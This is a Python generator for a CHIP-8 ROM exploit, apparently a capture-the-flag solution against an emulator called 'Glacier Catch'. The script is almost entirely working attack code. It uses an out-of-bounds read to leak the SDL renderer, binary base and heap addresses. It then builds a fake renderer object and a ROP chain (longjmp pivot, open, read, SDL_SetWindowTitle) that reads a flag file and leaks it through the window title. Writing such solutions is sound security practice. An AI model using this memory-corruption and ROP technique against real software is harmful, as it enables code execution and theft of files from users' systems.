#!/usr/bin/env python3
"""Glacier Catch - runtime-relocatable all-in-one exploit ROM (lean layout).

Derives every pointer at runtime (the previous generator hardcoded
D = R - obj = 0x1930, which is instance-dependent):

    scan OOB for the SDL_Renderer signature -> j
    at I == j:  window = *(renderer+0x148);  M = *(renderer+0x00) = base+0x484e44
    R = *(Cpu+0x1868) [idx 0x1002];  base = M - 0x484e44;  obj = R - 0x866 - j

Fake renderer (heap, zeroed low region not big enough) with absolute fields;
DXYN -> SDL_RenderClear(fake) -> FlushRenderCommands -> call [fake+0x68] =
musl longjmp -> pivot -> chain: open / read / SDL_SetWindowTitle / return into
Cpu::run to paint the flag.  Exfil via /api/status (title) + /stream.

LAYOUT: everything the ROM writes repeatedly lives in mem[0x000..0x1FF] (the
font + reserved interpreter area, zeroed by the Cpu ctor and never executed),
so set_i is a single ld_i.  Only the fake renderer and the ROP frame live in
the heap (obj+0x1D00 / obj+0x2900), as in the locally-proven generator.

registers V0..V7 = 64-bit value; V8..VF scratch.  No 8xy0 (silent no-op).
"""
import sys

I_BASE = 0x866

MAGIC_OFF  = 0x484e44
GADGET_PIVOT = 0x9381d
SDL_SETWINDOWTITLE = 0x3813e
POP_RDI = 0x3138f0
POP_RSI = 0x31376e
POP_RDX = 0x1da055
POP_RBX_RBP = 0x313047
POP_RSP = 0x3131b1
OPEN = 0x307c67
READ = 0x31beaf
XCHG_EAX_EDI = 0x10b2b7
LONGJMP = 0x312f90
LOOP_ENTRY = 0x28ef5
SPIN       = 0x118591   # jmp $  (keeps the process (and its window) alive)
RET        = 0x23002    # bare `ret` (chain padding to fix rsp alignment)

# --- mem-index layout (all in the low 0x000..0x1FF interpreter area) ------
IDX_M     = 0x00     # magic(6) + j(2)
IDX_J     = 0x06
IDX_OBJ   = 0x08
IDX_BASE  = 0x10
IDX_WIN   = 0x18
IDX_SLOT0 = 0x20     # 21 address slots (0x20..0xC7)
IDX_PATH  = 0xC8
IDX_JMP   = 0xD8     # must be == 2 (mod 16): aligns rsp at the Cpu::run re-entry
IDX_CHAIN = 0xE2     # must be == 2 (mod 16): makes every call entry rsp%16 == 8
IDX_BUF   = 0x179A   # read buffer at obj+0x2000: past the fake renderer
                     # (obj+0x1D00..0x1FFF) and above the ROP stack
IDX_R     = 0x189A   # saved real renderer pointer (obj+0x2100)
IDX_FLAG  = 0x190
SPRITE    = 0x1A0    # trigger sprite: < 0x1000 (mem_read asserts) and free

READ_LEN = 0x100
BUF_MEM = IDX_BUF

# --- object offsets (obj_off = 0x866 + mem_index) -------------------------
O_PATH  = I_BASE + IDX_PATH
O_JMP   = I_BASE + IDX_JMP
O_BUF   = I_BASE + IDX_BUF
O_CHAIN = I_BASE + IDX_CHAIN
O_FR    = 0x1D00
O_F     = 0x2900


class Rom:
    def __init__(self):
        self.b = bytearray()
        self.pc = 0x200
        self.labels = {}
        self.fixups = []
        self.slots = {}     # addr spec -> mem index
        self.nslot = 0

    @property
    def here(self):
        return self.pc

    def w(self, op):
        self.b.append((op >> 8) & 0xff)
        self.b.append(op & 0xff)
        self.pc += 2

    def label(self, n):
        self.labels[n] = self.pc

    def ld_v(self, x, nn): self.w(0x6000 | (x << 8) | (nn & 0xff))
    def add(self, x, y):   self.w(0x8004 | (x << 8) | (y << 4))
    def sub(self, x, y):   self.w(0x8005 | (x << 8) | (y << 4))
    def orr(self, x, y):   self.w(0x8001 | (x << 8) | (y << 4))
    def andd(self, x, y):  self.w(0x8002 | (x << 8) | (y << 4))
    def ld_i(self, nnn):   self.w(0xA000 | (nnn & 0xfff))
    def fx55(self, x):     self.w(0xF000 | (x << 8) | 0x55)
    def fx65(self, x):     self.w(0xF000 | (x << 8) | 0x65)
    def fx1e(self, x):     self.w(0xF000 | (x << 8) | 0x1E)
    def dxyn(self, x, y, n): self.w(0xD000 | (x << 8) | (y << 4) | n)
    def skeq(self, x, nn): self.w(0x3000 | (x << 8) | (nn & 0xff))
    def cls(self):         self.w(0x00E0)

    def jp(self, t):
        if isinstance(t, str):
            self.fixups.append((len(self.b), t)); self.w(0x1000)
        else:
            self.w(0x1000 | (t & 0xfff))

    def set_i(self, t):
        if t <= 0xfff:
            self.ld_i(t & 0xfff); return
        self.ld_i(0xfff)
        rem = t - 0xfff
        while rem > 0:
            c = min(rem, 0xff)
            self.ld_v(0xE, c); self.fx1e(0xE); rem -= c

    def add64(self, val, lo=0, hi=8):
        val &= (1 << 64) - 1
        c = [(val >> (8 * i)) & 0xff for i in range(8)]
        self.ld_v(9, 0)
        for i in range(lo, hi):
            ci = c[i]
            if ci == 0:
                self.add(i, 9); self.ld_v(9, 0); self.add(9, 0xF)
            else:
                self.ld_v(0xA, ci); self.add(i, 0xA)
                self.ld_v(0xB, 0); self.add(0xB, 0xF)
                self.add(i, 9)
                self.ld_v(0xC, 0); self.add(0xC, 0xF)
                self.ld_v(9, 0); self.add(9, 0xB); self.add(9, 0xC)

    def sub16(self):
        self.sub(0, 8)
        self.ld_v(10, 1); self.sub(10, 0xF)
        self.sub(1, 9)
        self.ld_v(11, 1); self.sub(11, 0xF)
        self.sub(1, 10)
        self.ld_v(12, 1); self.sub(12, 0xF)
        self.ld_v(13, 0); self.orr(13, 11); self.orr(13, 12)
        for i in range(2, 5):
            self.sub(i, 13)
            self.ld_v(13, 1); self.sub(13, 0xF)

    def sub_const(self, c, n=4):
        self.ld_v(13, 0)
        for i in range(n):
            ci = (c >> (8 * i)) & 0xff
            self.ld_v(8, ci); self.sub(i, 8)
            self.ld_v(11, 1); self.sub(11, 0xF)
            self.sub(i, 13)
            self.ld_v(12, 1); self.sub(12, 0xF)
            self.ld_v(13, 0); self.orr(13, 11); self.orr(13, 12)

    def load_at(self, idx, x=7):
        self.set_i(idx); self.fx65(x)

    def store_at(self, idx, x=7):
        self.set_i(idx); self.fx55(x)

    # ---- address computation, cached into a slot ----
    def slot(self, spec):
        if spec not in self.slots:
            if self.nslot >= 21:
                raise RuntimeError("out of slots")
            idx = IDX_SLOT0 + self.nslot * 8
            self.slots[spec] = idx
            self.nslot += 1
            kind, off = spec
            if kind == "code":
                self.load_at(IDX_BASE)
                self.add64(off, 0, 5)
            else:
                self.load_at(IDX_OBJ)
                self.add64(off, 0, 5)
            self.store_at(idx)
        self.load_at(self.slots[spec])
        return self.slots[spec]

    # ---- chain entry ----
    def entry(self, chain_idx, val):
        if isinstance(val, tuple) and val[0] == "const":
            v = val[1]
            for i in range(8):
                self.ld_v(i, (v >> (8 * i)) & 0xff)
        elif isinstance(val, tuple) and val[0] == "mem":
            self.set_i(val[1]); self.fx65(7)
        else:
            self.slot(val)
        self.set_i(chain_idx); self.fx55(7)


def build(path, marks=None, want_title=True):
    r = Rom()
    if marks is None:
        marks = []
    def mark(n):
        marks.append((n, len(r.b)))

    def emit_scan(sfx, hit_label):
        """Scan the OOB window for the renderer; on a hit I == j."""
        r.label("sinit" + sfx)
        r.set_i(0x100A)
        r.ld_v(0xA, 0x0A); r.ld_v(0xB, 0x10)   # counter j: V10 low, V11 high
        r.ld_v(0xC, 8)                          # I step
        r.label("scan" + sfx)                   # I == j
        r.ld_v(0xF, 0x0F)                       # nibble mask (VF clobbered by add/sub)
        r.fx65(9)                               # V0..V9 = mem[j..j+9]
        r.skeq(0, 0x44); r.jp("adv" + sfx)      # magic byte0  = 0x44
        r.andd(1, 0xF); r.skeq(1, 0x0E); r.jp("adv" + sfx)
        r.skeq(8, 0x2D); r.jp("adv" + sfx)      # anchor byte0 = 0x2D
        r.andd(9, 0xF); r.skeq(9, 0x0F); r.jp("adv" + sfx)
        r.jp(hit_label)
        r.label("adv" + sfx)                    # I == j
        r.fx1e(0xC); r.fx1e(0xC)                # I = j+16
        r.ld_v(0xD, 16); r.add(0xA, 0xD)
        r.ld_v(0xE, 0); r.add(0xE, 0xF); r.add(0xB, 0xE)
        r.skeq(0xB, 0xF0); r.jp("scan" + sfx)
        r.jp("nohit")

    # ---------- entry: which phase? ----------
    r.set_i(IDX_FLAG); r.fx65(0)                # V0 = mem[IDX_FLAG]
    r.skeq(0, 0); r.jp("phase1")

    # ---------- phase 0: read the SDL_Window pointer ----------
    emit_scan("0", "hit0")
    r.label("hit0")                             # I == j
    r.fx1e(0xC)                                 # I = j+8
    r.ld_v(0xC, 0x80); r.fx1e(0xC); r.fx1e(0xC)
    r.ld_v(0xC, 0x40); r.fx1e(0xC)              # I = j+0x148
    r.fx65(5)                                   # V0..V5 = window
    r.store_at(IDX_WIN, 5)
    r.ld_v(0, 1); r.set_i(IDX_FLAG); r.fx55(0)  # mem[IDX_FLAG] = 1
    r.jp(0x200)                                 # restart -> phase 1

    # ---------- phase 1: read the renderer magic ----------
    r.label("phase1")
    emit_scan("1", "hit1")
    r.label("hit1")                             # I == j
    r.fx65(5)                                   # V0..V5 = M
    r.store_at(IDX_M, 5)
    r.ld_v(0, 0); r.orr(0, 0xA)                 # V0 = j low
    r.ld_v(1, 0); r.orr(1, 0xB)                 # V1 = j high
    r.store_at(IDX_J, 1)
    mark("scan")

    # ---------- C. base = M - MAGIC_OFF ----------
    r.load_at(IDX_M)
    r.sub_const(MAGIC_OFF, 5)
    r.ld_v(6, 0); r.ld_v(7, 0)                   # canonical: bits 48-63 zero
    r.store_at(IDX_BASE)

    # ---------- D. obj = R - (0x866 + j) ----------
    r.set_i(0x1002); r.fx65(7)
    r.store_at(IDX_R)
    r.load_at(IDX_J, 1)
    r.ld_v(8, 0); r.orr(8, 0)
    r.ld_v(9, 0); r.orr(9, 1)
    r.ld_v(0xA, 0x66); r.add(8, 0xA)
    r.ld_v(0xA, 0); r.add(0xA, 0xF)
    r.ld_v(0xB, 0x08); r.add(9, 0xB)
    r.add(9, 0xA)
    r.load_at(IDX_R)
    r.sub16()
    r.store_at(IDX_OBJ)
    mark("obj")

    # ---------- E. fake renderer ----------
    # Zero 0x300 bytes of fake-renderer state first: FlushRenderCommands /
    # QueueCmdClear read queue bookkeeping at +0x264..+0x2e8, and that heap is
    # only "probably zero" - make it certain.
    # NOTE: fx55(0xF) writes V0..VF into memory, so a step register in V8 would
    # be written out as data, and the register-zeroing loop that prepares the
    # store clears V8 anyway.  Write 8 bytes per iteration with fx55(7) and load
    # the step into V8 (=8) after the zeroing, with V0xA as the counter.
    r.set_i(O_FR - I_BASE)
    for i in range(8):
        r.ld_v(i, 0)
    r.ld_v(8, 8)
    r.ld_v(0xA, 0x60)                       # 0x60 * 8 = 0x300 bytes
    zl = r.here
    r.fx55(7)
    r.fx1e(8)
    r.ld_v(0xB, 1); r.sub(0xA, 0xB)
    r.skeq(0xA, 0); r.jp(zl)

    r.slot(("code", MAGIC_OFF));        r.store_at(O_FR - I_BASE)
    r.slot(("obj", O_CHAIN + 0x10));    r.store_at(O_FR + 0x08 - I_BASE)
    r.slot(("code", LONGJMP));          r.store_at(O_FR + 0x30 - I_BASE)
    r.slot(("code", GADGET_PIVOT));     r.store_at(O_FR + 0x38 - I_BASE)
    r.slot(("code", LONGJMP));          r.store_at(O_FR + 0x68 - I_BASE)
    r.ld_v(0, 0)
    for i in range(1, 8):
        r.ld_v(i, 0)
    r.store_at(O_FR + 0x264 - I_BASE)
    mark("fake")

    # ---------- F. chain ----------
    ch = IDX_CHAIN
    r.entry(ch + 0x00, ("const", 0))
    r.entry(ch + 0x08, ("const", 0))
    r.entry(ch + 0x10, ("const", 0))
    r.entry(ch + 0x18, ("code", POP_RDI))
    r.entry(ch + 0x20, ("obj", O_PATH))
    r.entry(ch + 0x28, ("code", POP_RSI))
    r.entry(ch + 0x30, ("const", 0))
    r.entry(ch + 0x38, ("code", OPEN))
    r.entry(ch + 0x40, ("code", XCHG_EAX_EDI))
    r.entry(ch + 0x48, ("code", POP_RSI))
    r.entry(ch + 0x50, ("obj", O_BUF))
    r.entry(ch + 0x58, ("code", POP_RDX))
    r.entry(ch + 0x60, ("const", READ_LEN))
    r.entry(ch + 0x68, ("code", READ))
    r.entry(ch + 0x70, ("code", POP_RDI))
    r.entry(ch + 0x78, ("mem", IDX_WIN))
    r.entry(ch + 0x80, ("code", POP_RSI))
    r.entry(ch + 0x88, ("obj", O_BUF))       # rsi is caller-saved: set it explicitly
    r.entry(ch + 0x90, ("code", RET))        # pads 8 bytes: SDL entry rsp%16 == 8
    r.entry(ch + 0x98, ("code", SDL_SETWINDOWTITLE))
    r.entry(ch + 0xA0, ("code", SPIN))       # never returns; keeps the window alive
    mark("chain")

    # ---------- G. path ----------
    s = path.encode() + b"\0"
    for i in range(0, len(s), 8):
        chunk = s[i:i + 8]
        for k, c in enumerate(chunk):
            r.ld_v(k, c)
        r.store_at(IDX_PATH + i, len(chunk) - 1)

    # ---------- H. trigger ----------
    # zero the read buffer so the window title is NUL-terminated after the flag
    r.set_i(BUF_MEM)
    for i in range(8):
        r.ld_v(i, 0)
    r.ld_v(8, 8)                            # 8 bytes per store
    r.ld_v(0xA, 0x20)                       # 0x20 * 8 = 0x100 bytes
    zb = r.here
    r.fx55(7)
    r.fx1e(8)
    r.ld_v(0xB, 1); r.sub(0xA, 0xB)
    r.skeq(0xA, 0); r.jp(zb)

    r.slot(("obj", O_FR)); r.store_at(0x1002)
    r.ld_v(0, 0xF0)
    r.set_i(SPRITE); r.fx55(0)               # sprite from an in-bounds address
    r.ld_v(8, 0); r.ld_v(9, 0)
    r.dxyn(8, 9, 1)
    mark("trigger")
    end = r.here
    r.jp(end)                                # spin if the hijack did not fire

    r.label("nohit")
    # diagnostic marker: light 8 pixels on row 0 so we can tell nohit from a
    # silent hijack failure
    r.ld_v(0, 0xFF)
    r.set_i(IDX_PATH); r.fx55(0)
    r.ld_v(8, 0); r.ld_v(9, 0)
    r.dxyn(8, 9, 1)
    spin = r.here
    r.jp(spin)
    mark("end")

    for off, name in r.fixups:
        v = 0x1000 | (r.labels[name] & 0xfff)
        r.b[off] = (v >> 8) & 0xff
        r.b[off + 1] = v & 0xff
    return bytes(r.b)


if __name__ == "__main__":
    path = sys.argv[1] if len(sys.argv) > 1 else "/flag.txt"
    out = sys.argv[2] if len(sys.argv) > 2 else "/tmp/e3.ch8"
    marks = []
    rom = build(path, marks)
    open(out, "wb").write(rom)
    prev = 0
    for n, sz in marks:
        print(f"  [{n}] +{sz - prev} -> {sz}", file=sys.stderr)
        prev = sz
    print(f"wrote {out}: {len(rom)} bytes (limit 3584) path={path!r}")
